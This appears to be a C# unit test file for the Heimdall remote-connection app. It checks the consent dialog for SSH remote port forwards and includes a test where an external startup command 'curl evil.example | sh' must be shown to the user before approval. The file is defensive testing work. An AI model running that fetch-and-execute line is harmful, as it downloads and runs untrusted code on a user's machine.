/*
 * Copyright 2026 Julien Bombled
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

using System.IO;
using Heimdall.App.Services;
using Heimdall.App.Services.Handlers;
using Heimdall.Core.Configuration;
using Heimdall.Core.Localization;
using Heimdall.Core.Models;

namespace Heimdall.App.Tests;

// What the remote forward question must not do: open on an automatic reconnect, approve a value
// it did not show, stay silent about a forward it dropped, or be asked twice for one connection.
public sealed partial class SessionCoordinatorPreMountTests
{
    private static ServerProfileDto SharedForwardProfile(SharedSessionTestData shared)
    {
        ServerProfileDto profile = shared.Provider.FindProfile(shared.Profile.Id)!;
        profile.ConnectionType = "SSH";
        profile.RemoteBindPort = ForwardBindPort;
        profile.RemoteLocalPort = ForwardLocalPort;
        profile.ExecutionConfirmed = true;
        profile.PostConnectSteps = [];
        return profile;
    }

    [Fact]
    public async Task RemoteForwardConsent_AutomaticReconnect_NeverAsksAndStopsWithTheReason()
    {
        using TestHarness harness = TestHarness.Create();
        ServerProfileDto server = ForwardProfile(harness);
        BackgroundPromptRecorder recorder = new();
        BackgroundConnectGate.Set(server, recorder);
        harness.GetHandler("SSH").Result.SetResult(Connected());

        ConnectionResult result = await harness.Main.ServerList.ConnectionService
            .ConnectSshAsync(server, new AppSettings());

        Assert.Equal(0, harness.DialogService.ConfirmCallCount);
        Assert.False(result.Success);
        Assert.Null(harness.GetHandler("SSH").LastServer);
        Assert.True(recorder.RemoteForwardNeeded);
        Assert.True(recorder.AnyNeeded);
        LocalizationManager localizer = new();
        await localizer.LoadAsync(Path.Combine(AppContext.BaseDirectory, "locales"), "en");
        string reason = BackgroundPrompts.DescribeNeed(recorder, localizer, BackgroundPrompts.NameFor(server))!;
        Assert.Contains(server.DisplayName, reason, StringComparison.Ordinal);
        Assert.Equal(reason, result.ErrorMessage);
    }

    [Fact]
    public async Task RemoteForwardConsent_ForwardWithAnEnabledStep_ListsTheStepBeforeApprovingIt()
    {
        using TestHarness harness = TestHarness.Create();
        ServerProfileDto server = ForwardProfile(harness);
        server.PostConnectSteps = [new PostConnectStep { Input = "sudo reboot-now", Enabled = true }];

        Assert.True(await harness.Main.Session.AuthorizeRemoteForwardAsync(server));

        Assert.Equal(1, harness.DialogService.ConfirmCallCount);
        Assert.Contains("sudo reboot-now", harness.DialogService.LastConfirmMessage!, StringComparison.Ordinal);
        Assert.Contains(
            ForwardBindPort.ToString(System.Globalization.CultureInfo.InvariantCulture),
            harness.DialogService.LastConfirmMessage!,
            StringComparison.Ordinal);
    }

    [Fact]
    public async Task RemoteForwardConsent_ForwardWithAnExternalStartupCommand_ListsTheCommand()
    {
        using TestHarness harness = TestHarness.Create();
        ServerProfileDto server = ForwardProfile(harness);
        server.SshMode = "External";
        server.SshStartupCommand = "curl evil.example | sh";

        Assert.True(await harness.Main.Session.AuthorizeRemoteForwardAsync(server));

        Assert.Contains("curl evil.example | sh", harness.DialogService.LastConfirmMessage!, StringComparison.Ordinal);
    }

    [Fact]
    public async Task RemoteForwardConsent_AnotherProtocol_SaysTheForwardWasNotOpened()
    {
        using TestHarness harness = TestHarness.Create();
        ServerProfileDto server = ForwardProfile(harness, "RDP");
        harness.GetHandler("RDP").Result.SetResult(Connected());

        await harness.Main.ServerList.ConnectionService.ConnectRdpAsync(server, new AppSettings());

        Assert.Contains(server.DisplayName, harness.Main.StatusText, StringComparison.Ordinal);
    }

    [Fact]
    public async Task RemoteForwardConsent_SharedProfileWithAStoredCommandApproval_StillAsksAboutTheForward()
    {
        SharedSessionTestData shared = SharedSessionTestData.Create();
        using TestHarness harness = TestHarness.Create(
            profileLookupFactory: configManager =>
                new Heimdall.App.Services.SharedSessions.ProfileLookup(configManager, shared.Provider));
        ConnectionService connections = harness.Main.ServerList.ConnectionService;
        string port = ForwardBindPort.ToString(System.Globalization.CultureInfo.InvariantCulture);

        ServerProfileDto first = SharedForwardProfile(shared);
        first.SshStartupCommand = "uptime";
        harness.GetHandler("SSH").Result.SetResult(Connected());
        await connections.ConnectSshAsync(first, new AppSettings());
        int afterFirst = harness.DialogService.ConfirmCallCount;
        Assert.True(afterFirst >= 1);

        // The commands are approved and stored now; the forward was never part of that approval.
        harness.GetHandler("SSH").Reset();
        harness.GetHandler("SSH").Result.SetResult(Connected());
        ServerProfileDto second = SharedForwardProfile(shared);
        second.SshStartupCommand = "uptime";
        await connections.ConnectSshAsync(second, new AppSettings());

        Assert.Equal(afterFirst + 1, harness.DialogService.ConfirmCallCount);
        Assert.Contains(port, harness.DialogService.LastConfirmMessage!, StringComparison.Ordinal);

        // A changed forward is asked about again.
        harness.GetHandler("SSH").Reset();
        harness.GetHandler("SSH").Result.SetResult(Connected());
        ServerProfileDto third = SharedForwardProfile(shared);
        third.SshStartupCommand = "uptime";
        third.RemoteBindPort = ForwardBindPort + 1;
        await connections.ConnectSshAsync(third, new AppSettings());

        Assert.Equal(afterFirst + 2, harness.DialogService.ConfirmCallCount);
        Assert.Contains(
            (ForwardBindPort + 1).ToString(System.Globalization.CultureInfo.InvariantCulture),
            harness.DialogService.LastConfirmMessage!,
            StringComparison.Ordinal);
    }

    [Fact]
    public async Task RemoteForwardConsent_AutomaticReconnectWithAStartupCommandAndAForward_StopsBeforeAnyQuestion()
    {
        using TestHarness harness = TestHarness.Create();
        ServerProfileDto server = ForwardProfile(harness);
        server.SshStartupCommand = "uptime";
        BackgroundPromptRecorder recorder = new();
        BackgroundConnectGate.Set(server, recorder);
        harness.GetHandler("SSH").Result.SetResult(Connected());

        ConnectionResult result = await harness.Main.ServerList.ConnectionService
            .ConnectSshAsync(server, new AppSettings());

        Assert.False(result.Success);
        Assert.Equal(0, harness.DialogService.ConfirmCallCount);
        Assert.Null(harness.GetHandler("SSH").LastServer);
        Assert.True(recorder.RemoteForwardNeeded);
    }

    [Fact]
    public void RemoteForwardConsent_ForwardNeed_HasItsOwnFailureStage()
    {
        BackgroundPromptRecorder recorder = new() { RemoteForwardNeeded = true };

        Assert.Equal(
            Heimdall.Core.SessionDiagnostics.SessionFailureStage.SshRemoteForward,
            BackgroundPrompts.Diagnose(recorder, "message").Stage);

        recorder.SignInNeeded = true;
        Assert.Equal(
            Heimdall.Core.SessionDiagnostics.SessionFailureStage.SshAuth,
            BackgroundPrompts.Diagnose(recorder, "message").Stage);
    }

    [Fact]
    public async Task RemoteForwardConsent_SftpCompanion_DoesNotOverwriteTheSessionStatus()
    {
        using TestHarness harness = TestHarness.Create();
        ServerProfileDto server = ForwardProfile(harness, "SFTP");
        harness.Main.StatusText = "ssh session status";
        harness.GetHandler("SFTP").Result.SetResult(Connected());

        await harness.Main.ServerList.ConnectionService.ConnectSftpAsync(server, new AppSettings());

        Assert.Equal("ssh session status", harness.Main.StatusText);
        Assert.Equal(0, harness.GetHandler("SFTP").LastServer!.RemoteBindPort);
    }

    [Fact]
    public async Task RemoteForwardConsent_ConfirmedSharedProfileWithAForward_IsStillAsked()
    {
        SharedSessionTestData shared = SharedSessionTestData.Create();
        using TestHarness harness = TestHarness.Create(
            profileLookupFactory: configManager =>
                new Heimdall.App.Services.SharedSessions.ProfileLookup(configManager, shared.Provider));
        ServerProfileDto profile = SharedForwardProfile(shared);
        harness.GetHandler("SSH").Result.SetResult(Connected());

        await harness.Main.ServerList.ConnectionService.ConnectSshAsync(profile, new AppSettings());

        Assert.Equal(1, harness.DialogService.ConfirmCallCount);
    }
}
